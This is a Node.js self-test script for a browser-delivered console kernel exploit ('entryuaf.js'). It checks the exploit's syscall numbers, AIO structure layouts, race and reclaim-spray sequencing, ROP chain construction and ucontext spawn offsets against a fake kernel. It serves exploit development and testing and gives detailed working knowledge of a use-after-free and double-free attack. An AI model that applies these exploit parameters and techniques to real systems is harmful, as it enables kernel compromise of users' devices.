#!/usr/bin/env node
/*
 * entryuaf_selftest.js -- offline verification for exploit/native/entryuaf.js
 *
 * usage: node tools/tests/entryuaf_selftest.js
 *
 * Convention follows tools/tests/post_selftest.js: standalone node script,
 * PASS:/FAIL: lines, nonzero exit on any failure. No package.json in this
 * repo -- everything is stdlib (fs/path/vm).
 *
 * STRATEGY
 * --------
 * entryuaf.js is a browser-side payload script (no module exports). We run it
 * inside node's `vm` with:
 *   - a FAKE STAGE (a Buffer + DataView standing in for the WebProcess stage
 *     arena, with malloc / write8-64 / stage_offset stubs), and
 *   - a FAKE KERNEL (native_call dispatching scripted syscalls: socketpair,
 *     pipe, 669 submit handing back ids, 664 poll reporting a parked worker,
 *     662 delete, setsockopt/getsockopt recording + echoing RTHDR pktopts).
 * A tail appended before evaluation exports the module's globals onto
 * globalThis so the assertions can reach them.
 *
 * That gives three tiers of coverage:
 *   1. PURE builders (chain emission, request field map, delete-spam plan,
 *      slot allocator) verified byte-for-byte against the record.
 *   2. FULL DRY RUNS of eu_race_entry_uaf (the live NEXT) and
 *      eu_df_delete_delete (the proven 5/6 double-free) in WIN and LOSE
 *      modes, asserting the beacon sequence and the emitted ROP chain.
 *   3. The fire-readiness additions (T15-T20): the thrCreate ucontext spawn
 *      arm (the record-proven race mechanism), the discoveries request layout,
 *      the sprayPhase knob, the 662 result distribution, the reclaim dispatch,
 *      and the RUN config beacon.
 */
'use strict';

const fs = require('fs');
const path = require('path');
const vm = require('vm');

const ROOT = path.resolve(__dirname, '..', '..');
const ENTRYUAF = path.join(ROOT, 'exploit', 'native', 'entryuaf.js');

let failed = 0;
let passed = 0;
function expect(tag, cond, detail) {
  if (cond) {
    passed += 1;
    console.log('PASS: ' + tag + (detail ? ' -- ' + String(detail).slice(0, 110) : ''));
  } else {
    failed += 1;
    console.log('FAIL: ' + tag + (detail ? ' -- ' + String(detail).slice(0, 110) : ''));
  }
}

// ---------------------------------------------------------------------------
// Fake stage + fake kernel
// ---------------------------------------------------------------------------
const STAGE_SIZE = 0x40000; // deliberately larger than the real 0x20000 so the
const RESULT_OFF = 0xe000; // emulated mmap'd child stack (0x20000..0x30000) fits
const HEAP_OFFSET = 0x10000;
const MMAP_RET = 0x20000;

function makeSandbox(opts) {
  const o = opts || {};
  const stageBuf = Buffer.alloc(STAGE_SIZE);
  const stage_view = new DataView(stageBuf.buffer);
  const beacons = [];
  const pktopts = new Map(); // fd -> Buffer (recorded setsockopt bytes)
  let firstPktopt = null;
  // A pipe's payload is one buffer shared by its write-end and read-end. The
  // emu is single-threaded and eu_copy_to always does write()->read() back to
  // back on a fresh pipe, so a single "last pipe payload" slot is faithful
  // (keying by fd would miss: write uses wfd, read uses rfd).
  let lastPipe = null;
  const syscalls = []; // { sys, args } log
  let heapTop = 0x2000;
  let nextFd = 3;

  const w32 = (addr, v) => stage_view.setUint32(addr, Number(v) >>> 0, true);
  const w64 = (addr, v) => stage_view.setBigUint64(addr, BigInt.asUintN(64, typeof v === 'bigint' ? v : BigInt(v)), true);

  function malloc(len) {
    const off = (heapTop + 15) & ~15;
    heapTop = off + len;
    if (heapTop > RESULT_OFF) throw new Error('EMU stage heap exhausted at ' + heapTop);
    stageBuf.fill(0, off, off + len);
    return off;
  }
  function stage_offset(addr, size) {
    if (addr < 0 || addr + size > STAGE_SIZE) throw new Error('EMU stage_offset out of range: ' + addr + '+' + size);
    return addr;
  }
  function newFd() {
    return nextFd++;
  }

  const S = {
    read: 3, write: 4, close: 6, pipe: 42, socket: 97, socketpair: 135,
    setsockopt: 105, getsockopt: 118, nanosleep: 240, sched_yield: 331,
    mmap: 477, munmap: 73, thr_new: 455, thr_create: 430,
    aio_init: 670, submit: 669, del: 662, wait: 663, poll: 664, cancel: 666,
  };

  // Which id indices the 664 poll reports as STATE_PROCESSING (2). Default
  // [0] = "a worker is parked on id 0" so the state==2 gate passes.
  const pollState2 = o.pollState2 === undefined ? new Set([0]) : new Set(o.pollState2);
  // 'fixed' -> every getsockopt echoes the FIRST recorded pktopt (forces an
  // alias => WIN). 'echo' -> each echoes its own (=> LOSE).
  const aliasMode = o.aliasMode || 'echo';

  function native_call(wrapper, args, off, sys) {
    syscalls.push({ sys: sys, args: args });
    switch (sys) {
      case S.socketpair:
      case S.pipe: {
        const fdsAddr = args[args.length - 1];
        w32(fdsAddr, newFd());
        w32(fdsAddr + 4, newFd());
        return 0;
      }
      case S.socket:
        return newFd();
      case S.write: {
        const [, buf, len] = args;
        lastPipe = stageBuf.slice(buf, buf + len);
        return len;
      }
      case S.read: {
        const len = args[2];
        if (lastPipe) stageBuf.set(lastPipe.subarray(0, len), args[1]);
        return len;
      }
      case S.close:
        return 0;
      case S.mmap:
        return MMAP_RET;
      case S.munmap:
      case S.nanosleep:
      case S.sched_yield:
      case S.aio_init:
        return 0;
      case S.thr_new:
        return 0;
      case S.thr_create:
        return -1; // L76: PS5's normal SUCCESS convention is -1 in rax
      case S.submit: {
        const [, , count, , idsAddr] = args;
        for (let i = 0; i < count; i++) w32(idsAddr + i * 4, 0x2000 + i * 0x100);
        return 0;
      }
      case S.poll: {
        const [, count, out] = args;
        for (let i = 0; i < count; i++) w32(out + i * 4, pollState2.has(i) ? 2 : 1);
        return 0;
      }
      case S.del: {
        const [, , res] = args;
        w32(res, 0);
        return 0;
      }
      case S.wait: {
        const [, count, states] = args;
        for (let i = 0; i < count; i++) w32(states + i * 4, 2);
        return 0;
      }
      case S.cancel:
        return 0;
      case S.setsockopt: {
        const [fd, , , buf, len] = args;
        pktopts.set(fd, stageBuf.slice(buf, buf + len));
        if (!firstPktopt) firstPktopt = pktopts.get(fd);
        return 0;
      }
      case S.getsockopt: {
        const [fd, , , buf, len] = args;
        const rec = aliasMode === 'fixed' ? firstPktopt : pktopts.get(fd);
        if (rec) stageBuf.set(rec.subarray(0, len), buf);
        return 0;
      }
      default:
        return 0;
    }
  }

  const targets = {
    syscall_wrapper: 0x8046d0e0,
    pop_rdi: 0x288b2, pop_rsi: 0x1ee7a, pop_rdx: 0x29420c,
    pop_rcx: 0x80537, pop_r8: 0x8ce1c, pop_r9: 0x80536,
    pop_rax: 0x3c71e, pop_rsp: 0xa1488,
    store: 0x385af, load: 0x9b7e7, ret: 0x1750,
  };

  const sandbox = {
    console,
    // stage / arena (arena.js stand-ins)
    stage_view, stageBuf,
    malloc, stage_offset,
    write8: (a, v) => stage_view.setUint8(a, Number(v) & 0xff),
    write16: (a, v) => stage_view.setUint16(a, Number(v) & 0xffff, true),
    write32: w32,
    write64: w64,
    read8: (a) => stage_view.getUint8(a),
    read16: (a) => stage_view.getUint32(a, true),
    read32: (a) => stage_view.getUint32(a, true),
    read64: (a) => stage_view.getBigUint64(a, true),
    alloc_string: (s) => { const a = malloc(s.length + 1); for (let i = 0; i < s.length; i++) stage_view.setUint8(a + i, s.charCodeAt(i)); return a; },
    arena_mark: () => heapTop,
    arena_release: () => {},
    // boot.js / core.js stand-ins
    RESULT_OFF, HEAP_OFFSET, STAGE_SIZE,
    native_context: { stage: { backing: stageBuf }, targets: targets },
    native_call,
    beacon: (tag, data) => beacons.push({ tag: String(tag), data: String(data) }),
    flush_beacons: () => {},
    to_number: (v) => (typeof v === 'bigint' ? Number(v) : v),
    to_bigint: (v) => (typeof v === 'bigint' ? v : BigInt(v)),
    hex64: (v) => '0x' + BigInt.asUintN(64, BigInt(v)).toString(16),
  };

  // T14 tier: pretend kernel.js IS loaded. eu_syscall defers to kern_syscall
  // and eu_spawn_child defers to kernel_create_racer_thread when both are
  // present -- verify the reuse path, not just the fallback.
  if (o.withKernelJs) {
    sandbox.kern_syscall = (id, args) => native_call(0, args, 0, id);
    sandbox.krw_reset_results = () => {};
    sandbox.kernel_create_racer_thread = (calls) => {
      syscalls.push({ sys: 'KRT', args: [calls.length] });
      return { tid: 4242, stack_base: MMAP_RET, stack_size: 0x10000 };
    };
  }
  // Otherwise kern_syscall / kernel_create_racer_thread / kernel_exploit stay
  // ABSENT so eu_syscall + eu_spawn_child take their self-contained fallback
  // paths (the ones under test in T1-T13).

  const EXPORTS = [
    'EU_SYS', 'EU_AIO', 'EU_TUNING', 'EU_DEFAULTS', 'EU_UTS',
    'eu_syscall', 'eu_errno', 'eu_hex', 'eu_beacon',
    'eu_build_child_chain', 'eu_build_delete_spam', 'eu_copy_to',
    'eu_child_stack', 'eu_spawn_child', 'eu_spawn_child_thrNew', 'eu_spawn_child_thrCreate',
    'eu_aio_init', 'eu_write_request', 'eu_request_fields', 'eu_submit_blocked_reads',
    'eu_read_ids', 'eu_hex_bytes', 'eu_poll', 'eu_wait', 'eu_delete', 'eu_cancel', 'eu_prime_pool',
    'eu_next_slot', 'eu_rthdr_spray', 'eu_detect_alias', 'eu_read_walk_counter',
    'eu_reclaim', 'eu_result_distribution', 'eu_check_sink',
    'eu_feed', 'eu_state2_gate', 'eu_race_entry_uaf', 'eu_df_delete_delete', 'eu_run', 'eu_postWin',
  ];

  const ctx = vm.createContext(sandbox);
  vm.runInContext(fs.readFileSync(ENTRYUAF, 'utf8'), ctx, { filename: 'entryuaf.js' });
  // Export via the completion value of a second run: top-level `const`s live in
  // the context's lexical scope (not on the sandbox object), and globalThis
  // assignments don't mirror back either, so we evaluate an object literal
  // that closes over them and take its value.
  const eu = vm.runInContext('({' + EXPORTS.map((n) => n + ':' + n).join(',') + '})', ctx);

  return { ctx, sandbox, eu, beacons, syscalls, pktopts, targets, stage_view, stageBuf, malloc, w32, w64,
    heapTop: () => heapTop };
}

function beaconTags(beacons) {
  return beacons.map((b) => b.tag);
}
function findBeacon(beacons, tag, re) {
  return beacons.find((b) => b.tag === tag && (re === undefined || re.test(b.data)));
}
function indexOfTag(beacons, tag) {
  return beacons.findIndex((b) => b.tag === tag);
}

// ---------------------------------------------------------------------------
console.log('== entryuaf.js offline self-test ==\n');

// --- T1: the module loads --------------------------------------------------
{
  const sb = makeSandbox();
  expect('T1 loads without throwing', !!sb.eu, 'globalThis.__eu captured');
  const eu = sb.eu;
  expect('T1 exports present',
    ['EU_SYS', 'EU_AIO', 'EU_TUNING', 'EU_DEFAULTS', 'eu_run', 'eu_race_entry_uaf', 'eu_df_delete_delete',
      'eu_build_child_chain', 'eu_build_delete_spam', 'eu_request_fields'].every((k) => eu[k] !== undefined),
    'EU_* consts + entry points');
}

// --- T2/T3/T4: the record constants ----------------------------------------
{
  const eu = makeSandbox().eu;
  const SYS = eu.EU_SYS;
  const checks = [
    ['read', 3], ['write', 4], ['close', 6], ['pipe', 42], ['socket', 97],
    ['socketpair', 135], ['setsockopt', 105], ['getsockopt', 118], ['nanosleep', 240],
    ['sched_yield', 331], ['mmap', 477], ['munmap', 73], ['thr_new', 455], ['thr_create', 430],
    ['aio_init', 670], ['aio_submit_cmd', 669], ['aio_multi_delete', 662],
    ['aio_multi_wait', 663], ['aio_multi_poll', 664], ['aio_multi_cancel', 666],
  ];
  const bad = checks.filter(([k, v]) => SYS[k] !== v);
  expect('T2 syscall numbers match the record', bad.length === 0, bad.length ? JSON.stringify(bad) : '20/20 (669/662/663/664/666/670 + socketpair=135)');

  const A = eu.EU_AIO;
  const ac = [
    ['REQ_SIZE', 0x28], ['ENTRY_SIZE', 0x58], ['OBJ_SIZE', 0x160], ['WAITER_SIZE', 0x38],
    ['EBUSY', 0x80020010], ['ID_INVALID', 0x80020003], ['DEFAULT_CLASS', 3],
    ['STATE_PENDING', 1], ['STATE_PROCESSING', 2], ['STATE_COMPLETE', 3], ['STATE_ABORTED', 4],
    ['CMD_READ', 1], ['CMD_WRITE', 2], ['CMD_MULTI_READ', 0x1001], ['CMD_MULTI_WRITE', 0x1002],
    ['DONE_SENTINEL', 0xdead],
  ];
  const abad = ac.filter(([k, v]) => A[k] !== v);
  expect('T3 AIO constants match the record', abad.length === 0, abad.length ? JSON.stringify(abad) : '16/16 (0x28/0x58/0x160/0x38 + states + cmds)');

  const T = eu.EU_TUNING;
  const tc = [['waiters', 18], ['requests', 13], ['churnBefore', 32], ['churnAfter', 256],
    ['sprays', 64], ['workerBlockers', 24], ['waitTimeoutUs', 10000]];
  const tbad = tc.filter(([k, v]) => T[k] !== v);
  expect('T4 EU_TUNING === Relapse published knobs', tbad.length === 0,
    tbad.length ? JSON.stringify(tbad) : 'waiters18/req13/churn32+256/sprays64/blockers24/timeout10000us');
}

// --- T5: child ROP chain emission (pure) -----------------------------------
{
  const sb = makeSandbox();
  const eu = sb.eu;
  const t = sb.targets;
  const chain = eu.eu_build_child_chain(
    [{ rax: 662, address: t.syscall_wrapper, args: [0x1234, 1, 0x5678] }], t, 0x9999);
  const q = chain.qwords;
  expect('T5 chain length = 1 call (15 qw) + tail (15 qw) = 30', q.length === 30 && chain.len === 240,
    'len=' + q.length + ' bytes=' + chain.len);
  expect('T5 per-call shape pop_rax+rax+6x(pop_reg+arg)+addr',
    q[0] === BigInt(t.pop_rax) && q[1] === 662n && q[2] === BigInt(t.pop_rdi) && q[3] === 0x1234n &&
    q[4] === BigInt(t.pop_rsi) && q[5] === 1n && q[6] === BigInt(t.pop_rdx) && q[7] === 0x5678n &&
    q[8] === BigInt(t.pop_rcx) && q[9] === 0n && q[10] === BigInt(t.pop_r8) && q[11] === 0n &&
    q[12] === BigInt(t.pop_r9) && q[13] === 0n && q[14] === BigInt(t.syscall_wrapper),
    'q[0..14] verified (args[3..5] default to 0)');
  expect('T5 sleep tail shape',
    q[15] === BigInt(t.pop_rax) && q[16] === 240n && q[17] === BigInt(t.pop_rdi) && q[18] === 0x9999n &&
    q[29] === BigInt(t.syscall_wrapper),
    'nanosleep tail + syscall_wrapper');
  // missing args default to 0; address falls back to ret
  const c2 = eu.eu_build_child_chain([{ rax: 3 }], t, 0x1111);
  expect('T5 missing args default to 0 / address falls back to ret',
    c2.qwords[3] === 0n && c2.qwords[14] === BigInt(t.ret), '1-arg call');
  // 3 calls
  const c3 = eu.eu_build_child_chain(
    [{ rax: 1 }, { rax: 2 }, { rax: 3 }], t, 0x2222);
  expect('T5 3 calls -> 60 qwords / 480 bytes', c3.qwords.length === 60 && c3.len === 480,
    'len=' + c3.qwords.length);
  // every qword is a uint64 BigInt
  expect('T5 all qwords are uint64 BigInts',
    c3.qwords.every((v) => typeof v === 'bigint' && v >= 0n && v < 2n ** 64n), '60/60');
  // wraps at 2^64
  const cw = eu.eu_build_child_chain([{ rax: 2n ** 64n + 5n, address: 7n }], t, 0x3333);
  expect('T5 qword wraps mod 2^64', cw.qwords[1] === 5n, 'rax=2^64+5 -> ' + cw.qwords[1]);
}

// --- T6: request field map + writer (pure) ---------------------------------
{
  const sb = makeSandbox();
  const eu = sb.eu;
  const wp = eu.eu_request_fields('workerpark', 1, 0xBEEF, 7);
  const kj = eu.eu_request_fields('kerneljs', 1, 0xBEEF, 7);
  expect('T6 workerpark layout: +0x08=nbytes +0x10=sink +0x20=fd (STATE L6181, proven)',
    wp.nbytesOff === 0x08 && wp.sinkOff === 0x10 && wp.fdOff === 0x20 && wp.stride === 0x28,
    JSON.stringify({ n: wp.nbytesOff, s: wp.sinkOff, f: wp.fdOff }));
  expect('T6 kerneljs layout: +0x08=buf +0x10=length (kernel_aio_race)',
    kj.nbytesOff === 0x10 && kj.sinkOff === 0x08 && kj.fdOff === 0x20, 'A/B ordering');

  // the writer honours the map (read the bytes back out of the fake stage)
  const reqs = sb.malloc(0x28);
  eu.eu_write_request(reqs, 0, { nbytes: 1, sink: 0xBEEF, readFd: 7, layout: 'workerpark' });
  expect('T6 writer emits workerpark bytes',
    sb.stage_view.getUint32(reqs + 0x08, true) === 1 &&
    sb.stage_view.getUint32(reqs + 0x10, true) === 0xBEEF &&
    sb.stage_view.getUint32(reqs + 0x20, true) === 7, 'nbytes/sink/fd');
  eu.eu_write_request(reqs, 0, { nbytes: 1, sink: 0xBEEF, readFd: 7, layout: 'kerneljs' });
  expect('T6 writer emits kerneljs bytes',
    sb.stage_view.getUint32(reqs + 0x10, true) === 1 &&
    sb.stage_view.getUint32(reqs + 0x08, true) === 0xBEEF &&
    sb.stage_view.getUint32(reqs + 0x20, true) === 7, 'swapped');
  expect('T6 request[0] hex dump helper', eu.eu_hex_bytes(reqs, 4).length === 8, 'eu_hex_bytes');
}

// --- T7: delete-spam plan (pure) -------------------------------------------
{
  const sb = makeSandbox();
  const eu = sb.eu;
  const t = sb.targets;
  const ids = [0x209f, 0x1209f, 0x20a0];
  const addrs = [0x4000, 0x4004, 0x4008];
  const spam = eu.eu_build_delete_spam(ids, addrs, 0x4100, 2, 0, 0x4200);
  expect('T7 spam = rounds x ids, no sleeps when spacing=0',
    spam.length === 6, spam.length + ' calls');
  expect('T7 every spam call is a 662(id,1,res+n*4) -- distinct per-id result slot',
    spam.every((c, n) => c.rax === 662 && c.address === t.syscall_wrapper && c.args[1] === 1 && c.args[2] === 0x4100 + n * 4),
    'rax=662 count=1 res=base+n*4');
  const spam2 = eu.eu_build_delete_spam(ids, addrs, 0x4100, 3, 100, 0x4200);
  const dels = spam2.filter((c) => c.rax === 662);
  const sleeps = spam2.filter((c) => c.rax === 240);
  expect('T7 spacing inserts sleeps between rounds but not after the last',
    dels.length === 9 && sleeps.length === 2 && spam2.length === 11,
    dels.length + ' deletes + ' + sleeps.length + ' sleeps');
}

// --- T8: slot allocator bounds (pure) --------------------------------------
{
  const sb = makeSandbox();
  const eu = sb.eu;
  const slots = [];
  for (let i = 0; i < 100; i++) slots.push(eu.eu_next_slot());
  expect('T8 slots stay in [RESULT_OFF+8, HEAP_OFFSET) and are 8-aligned',
    slots.every((s) => s >= RESULT_OFF + 8 && s < HEAP_OFFSET && s % 8 === 0),
    'range 0x' + (RESULT_OFF + 8).toString(16) + '..0x' + HEAP_OFFSET.toString(16));
}

// --- T9: DRY RUN -- eu_race_entry_uaf WIN ----------------------------------
{
  const sb = makeSandbox({ aliasMode: 'fixed' });
  const eu = sb.eu;
  const res = eu.eu_race_entry_uaf({ ids: 8, deleteRounds: 20, sprayCount: 64 });
  expect('T9 race returns won=true with an alias pair',
    res && res.won === true && res.alias && res.alias.a === 0 && res.alias.b === 1,
    res ? JSON.stringify({ won: res.won, alias: res.alias }) : 'null');
  const tags = beaconTags(sb.beacons);
  // Exact emitted order: RACE start -> aio_init -> [prime submit: REQ, AIO, AIO,
  // PRIME] -> [victim submit: REQ, AIO, AIO] -> GATE -> CHILD -> FEED -> RACE
  // post-poll -> RECLAIM -> ALIAS -> RACE WON -> POSTWIN.
  const seq = ['EU_RACE', 'EU_AIO', 'EU_REQ', 'EU_AIO', 'EU_PRIME', 'EU_REQ', 'EU_AIO',
    'EU_GATE', 'EU_CHILD', 'EU_FEED', 'EU_RECLAIM', 'EU_ALIAS', 'EU_RACE', 'EU_POSTWIN'];
  let cursor = -1;
  let brokenAt = null;
  for (const tag of seq) {
    const i = tags.indexOf(tag, cursor + 1);
    if (i === -1) { brokenAt = tag + ' (after ' + (cursor === -1 ? 'start' : tags[cursor]) + ')'; break; }
    cursor = i;
  }
  expect('T9 beacon sequence RUN->AIO->PRIME->SUBMIT->REQ->GATE->CHILD->FEED->RECLAIM->ALIAS->RACE->POSTWIN',
    brokenAt === null, brokenAt === null ? 'in order' : 'broken at ' + brokenAt);
  const gate = findBeacon(sb.beacons, 'EU_GATE', /state2=0/);
  expect('T9 state==2 gate passed on id 0', !!gate, gate ? gate.data.slice(0, 60) : 'missing');
  const child = findBeacon(sb.beacons, 'EU_CHILD', /calls=160/);
  expect('T9 child delete-spam plan built (8 ids x 20 rounds = 160 calls)', !!child,
    child ? child.data : 'missing');
  const reclaim = findBeacon(sb.beacons, 'EU_RECLAIM', /sprayed=64/);
  expect('T9 128-class RTHDR reclaim sprayed', !!reclaim, reclaim ? reclaim.data.slice(0, 60) : 'missing');
  const postwin = findBeacon(sb.beacons, 'EU_POSTWIN', /flipOidKind/);
  expect('T9 post-win hands off to the Relapse chain', !!postwin, postwin ? postwin.data.slice(0, 70) : 'missing');
  // the child chain actually landed in the emulated stack and contains 662s.
  // Per-call layout is 15 qwords; the rax value (662) is qword index 1+i*15,
  // i.e. byte offset (1+i*15)*8, stored as a uint64 (low 4 bytes = 662 LE).
  const chainAddr = MMAP_RET + 0x200;
  let saw662 = 0;
  for (let i = 0; i < 160; i++) {
    if (sb.stage_view.getUint32(chainAddr + (1 + i * 15) * 8, true) === 662) saw662++;
  }
  expect('T9 emitted ROP chain on the child stack carries 160 x 662', saw662 === 160,
    'scanned ' + saw662 + '/160 rax slots');
}

// --- T10: DRY RUN -- eu_race_entry_uaf LOSE --------------------------------
{
  const sb = makeSandbox({ aliasMode: 'echo' });
  const eu = sb.eu;
  const res = eu.eu_race_entry_uaf({ ids: 8, deleteRounds: 20, sprayCount: 64 });
  expect('T10 no alias -> won=false', res && res.won === false, res ? JSON.stringify({ won: res.won }) : 'null');
  expect('T10 ALIAS none beaconed', !!findBeacon(sb.beacons, 'EU_ALIAS', /none/), 'detect A negative');
  expect('T10 RACE LOST beaconed', !!findBeacon(sb.beacons, 'EU_RACE', /^LOST/), 'race result');
  expect('T10 walkCounter read (wc==0 expected post-race)',
    !!findBeacon(sb.beacons, 'EU_WC', /value=0/), 'detect B diagnostic');
}

// --- T11: gate timeout path -------------------------------------------------
{
  const sb = makeSandbox({ aliasMode: 'fixed', pollState2: [] });
  const eu = sb.eu;
  const res = eu.eu_race_entry_uaf({ ids: 8, pollBudget: 5, pollSpacingUs: 0 });
  expect('T11 no id reaches state 2 -> gate fail, no crash',
    res && res.won === false && res.reason === 'gate', JSON.stringify(res && { won: res.won, reason: res.reason }));
  expect('T11 GATE TIMEOUT beaconed', !!findBeacon(sb.beacons, 'EU_GATE', /TIMEOUT/), 'idle-pool diagnostic');
  expect('T11 aborts before spawning the child', indexOfTag(sb.beacons, 'EU_CHILD') === -1, 'no child');
  expect('T11 aborts before the reclaim spray', indexOfTag(sb.beacons, 'EU_RECLAIM') === -1, 'no spray');
}

// --- T12: DRY RUN -- eu_df_delete_delete (the proven 5/6 DF) WIN ------------
{
  const sb = makeSandbox({ aliasMode: 'fixed' });
  const eu = sb.eu;
  const res = eu.eu_df_delete_delete({ deleteDeleteCount: 2, sprayCount: 64 });
  expect('T12 DF arm returns won=true', res && res.won === true, res ? JSON.stringify({ won: res.won }) : 'null');
  const submit = findBeacon(sb.beacons, 'EU_AIO', /count=2\|class=3/);
  expect('T12 DF submits count=2 class=3 (STATE L5702)', !!submit, submit ? submit.data.slice(0, 70) : 'missing');
  const cmdBeacon = findBeacon(sb.beacons, 'EU_AIO', /cmd=0x1001/);
  expect('T12 DF uses cmd 0x1001 (MULTI_READ)', !!cmdBeacon, 'cmd knob');
  const parentDel = findBeacon(sb.beacons, 'EU_DF', /parent del/);
  expect('T12 parent fires 662(id0) -- the second half of the TOCTOU', !!parentDel,
    parentDel ? parentDel.data.slice(0, 60) : 'missing');
  const childSpawn = findBeacon(sb.beacons, 'EU_CHILD', /calls=1/);
  expect('T12 child spawns a single 662(id0)', !!childSpawn, childSpawn ? childSpawn.data : 'missing');
  const dels = sb.syscalls.filter((c) => c.sys === 662);
  expect('T12 exactly one 662 executed on the main thread (child is in its chain)',
    dels.length === 1, dels.length + ' main-thread deletes');
  expect('T12 DF WON + post-win', !!findBeacon(sb.beacons, 'EU_DF', /^WON/) &&
    !!findBeacon(sb.beacons, 'EU_POSTWIN', /flipOidKind/), 'win path');
}

// --- T13: eu_run shape dispatch + reqLayout knob ----------------------------
{
  const sb = makeSandbox({ aliasMode: 'fixed' });
  const eu = sb.eu;
  const a = eu.eu_run({ raceShape: 'deleteDelete', sprayCount: 8 });
  expect('T13 eu_run({raceShape:deleteDelete}) takes the DF arm',
    !!findBeacon(sb.beacons, 'EU_RUN', /shape=deleteDelete/) && !!findBeacon(sb.beacons, 'EU_DF', /start/),
    'dispatch');
  sb.beacons.length = 0;
  const b = eu.eu_run({ raceShape: 'entryUaf', ids: 4, deleteRounds: 2, sprayCount: 8 });
  expect('T13 eu_run() default takes the entry-UAF arm',
    !!findBeacon(sb.beacons, 'EU_RUN', /shape=entryUaf/) && !!findBeacon(sb.beacons, 'EU_RACE', /start/),
    'dispatch');
  sb.beacons.length = 0;
  const c = eu.eu_run({ reqLayout: 'kerneljs', ids: 4, deleteRounds: 2, sprayCount: 8 });
  const req = findBeacon(sb.beacons, 'EU_REQ', /layout=kerneljs/);
  expect('T13 reqLayout knob threads through to the submitted request',
    !!req, req ? req.data.slice(0, 80) : 'missing');
  // the kerneljs ordering must put nbytes(1) at +0x10, not +0x08
  if (req) {
    const hex = req.data.split('req0=')[1];
    expect('T13 kerneljs req0 bytes: sink@+0x08, nbytes=1@+0x10',
      hex.slice(16, 24) !== '0100000000000000' && hex.slice(32, 48) === '0100000000000000',
      hex.slice(0, 48));
  }
}

// --- T14: load-order independence (kernel.js absent vs present) -------------
{
  // Absent: exercised by T1-T13 (the fallback paths). Present: withKernelJs
  // injects kern_syscall + kernel_create_racer_thread BEFORE the module
  // evaluates, and eu_spawn_child / eu_syscall must defer to them.
  const sb = makeSandbox({ aliasMode: 'fixed', withKernelJs: true });
  const eu = sb.eu;
  // Request 'thrNew' to exercise the kernel.js defer (the DEFAULT is now
  // 'thrCreate', which builds its own ucontext and does not defer).
  const child = eu.eu_spawn_child([{ rax: 662, address: sb.targets.syscall_wrapper, args: [1, 1, 2] }], 'thrNew');
  expect('T14 thrNew defers to kernel.js kernel_create_racer_thread when loaded',
    child && child.tid === 4242, child ? 'tid=' + child.tid : 'null');
  expect('T14 beacon records the kernel.js child mechanism',
    !!findBeacon(sb.beacons, 'EU_CHILD', /mech=kerneljs_thrnew/), 'mechanism knob');
  // the DEFAULT (thrCreate) must NOT defer even with kernel.js loaded -- the
  // mechanism knob wins over load-order.
  const childTC = eu.eu_spawn_child([{ rax: 662, address: sb.targets.syscall_wrapper, args: [1, 1, 2] }]);
  expect('T14 default (thrCreate) ignores the kernel.js defer -- knob wins',
    childTC && childTC.mech === 'thrCreate', childTC ? 'mech=' + childTC.mech : 'null');
  expect('T14 eu_syscall defers to kern_syscall', eu.eu_syscall(662, [0x209f, 1, 0]) === 0,
    'deferred driver returns the emulated 662 result');
}

// --- T15: thrCreate spawn arm (the record-proven race mechanism) -------------
{
  const sb = makeSandbox({ aliasMode: 'fixed' });
  const eu = sb.eu;
  const t = sb.targets;
  const child = eu.eu_spawn_child(
    [{ rax: 662, address: t.syscall_wrapper, args: [1, 1, 2] }], 'thrCreate');
  expect('T15 thrCreate arm spawns (thr_create -1 = PS5 success, L76)',
    child && child.mech === 'thrCreate', child ? 'mech=' + child.mech + ' tid=' + child.tid : 'null');
  // the ucontext frame carries the galberik greg offsets (STATE L5695-5697)
  const frame = child.frame;
  expect('T15 ucontext frame: RIP@0xe0=pop_rsp, MAGIC@0x108=0x480 (STATE L5695)',
    sb.stage_view.getBigUint64(frame + eu.EU_UTS.RIP_OFF, true) === BigInt(t.pop_rsp) &&
    sb.stage_view.getBigUint64(frame + eu.EU_UTS.MAGIC_OFF, true) === BigInt(eu.EU_UTS.MAGIC),
    'frame@0x' + frame.toString(16));
  const tc = sb.syscalls.filter((c) => c.sys === 430);
  expect('T15 thr_create(430) issued once with the frame as arg0',
    tc.length === 1 && tc[0].args[0] === frame, 'sys 430 x1');
  expect('T15 CHILD beacon names the thrCreate mechanism',
    !!findBeacon(sb.beacons, 'EU_CHILD', /mech=thrCreate/), 'mech beacon');
  // the child chain still lands on the mmap'd stack (eu_child_stack is shared)
  const chainAddr = MMAP_RET + 0x200;
  expect('T15 thrCreate child chain on the stack carries the 662',
    sb.stage_view.getUint32(chainAddr + 8, true) === 662, 'rax slot at chain+8');
}

// --- T16: discoveries request layout (DISCOVERIES L78, buf@+0x00) -----------
{
  const sb = makeSandbox();
  const eu = sb.eu;
  const d = eu.eu_request_fields('discoveries', 1, 0xBEEF, 7);
  expect('T16 discoveries layout: +0x00=buf +0x08=nbytes +0x20=fd (DISCOVERIES L78)',
    d.nbytesOff === 0x08 && d.sinkOff === 0x00 && d.fdOff === 0x20 && d.layout === 'discoveries',
    JSON.stringify({ n: d.nbytesOff, s: d.sinkOff, f: d.fdOff }));
  const reqs = sb.malloc(0x28);
  eu.eu_write_request(reqs, 0, { nbytes: 1, sink: 0xBEEF, readFd: 7, layout: 'discoveries' });
  expect('T16 writer emits discoveries bytes (buf@+0x00, not +0x10)',
    sb.stage_view.getUint32(reqs + 0x00, true) === 0xBEEF &&
    sb.stage_view.getUint32(reqs + 0x08, true) === 1 &&
    sb.stage_view.getUint32(reqs + 0x20, true) === 7 &&
    sb.stage_view.getUint32(reqs + 0x10, true) === 0, 'buf/nbytes/fd, +0x10 clear');
}

// --- T17: sprayPhase knob (@research's first-move) --------------------------
{
  function reclaimVsPostPoll(sprayPhase) {
    const sb = makeSandbox({ aliasMode: 'fixed' });
    sb.eu.eu_race_entry_uaf({ ids: 4, deleteRounds: 2, sprayCount: 8, sprayPhase: sprayPhase });
    const b = sb.beacons;
    return {
      reclaimIdx: b.findIndex((x) => x.tag === 'EU_RECLAIM'),
      postIdx: b.findIndex((x) => x.tag === 'EU_RACE' && /^post poll/.test(x.data)),
    };
  }
  const post = reclaimVsPostPoll('postPoll');
  expect('T17 sprayPhase=postPoll (default): reclaim AFTER the post-race poll',
    post.reclaimIdx !== -1 && post.postIdx !== -1 && post.reclaimIdx > post.postIdx,
    'reclaim@' + post.reclaimIdx + ' postPoll@' + post.postIdx);
  const pre = reclaimVsPostPoll('prePoll');
  expect('T17 sprayPhase=prePoll: reclaim BEFORE the post-race poll (first move)',
    pre.reclaimIdx !== -1 && pre.postIdx !== -1 && pre.reclaimIdx < pre.postIdx,
    'reclaim@' + pre.reclaimIdx + ' postPoll@' + pre.postIdx);
}

